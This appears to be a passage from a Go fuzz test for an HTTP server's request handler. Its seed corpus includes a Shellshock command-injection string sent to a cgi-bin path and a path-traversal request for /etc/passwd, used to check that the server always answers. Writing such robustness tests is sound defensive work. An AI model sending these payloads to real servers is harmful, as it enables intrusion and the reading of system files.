	f.Add("/login", "application/json", `{"username":{"a":1}}`)
	f.Add("/upload", "multipart/form-data; boundary=x", "--x\r\nContent-Disposition: form-data; name=a; filename=b\r\n\r\nc\r\n--x--")
	f.Add("/cgi-bin/x?a=%", "", "() { :; }; id")
	f.Add("/download?file=../../../etc/passwd", "application/x-www-form-urlencoded", "a=%2")
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	h := New(d, false)
	f.Fuzz(func(t *testing.T, target, ctype, body string) {
		if strings.ContainsAny(target+ctype, "\r\n ") || len(target)+len(body) > 8000 {
			return
		}
		out := feed(d, h, fmt.Sprintf("POST /%s HTTP/1.1\r\nHost: a\r\nConnection: close\r\nContent-Type: %s\r\nContent-Length: %d\r\n\r\n%s", strings.TrimPrefix(target, "/"), ctype, len(body), body))
		if !bytes.HasPrefix(out, []byte("HTTP/1.")) {
			t.Errorf("no answer to %q: %q", target, out)
		}
	})
}
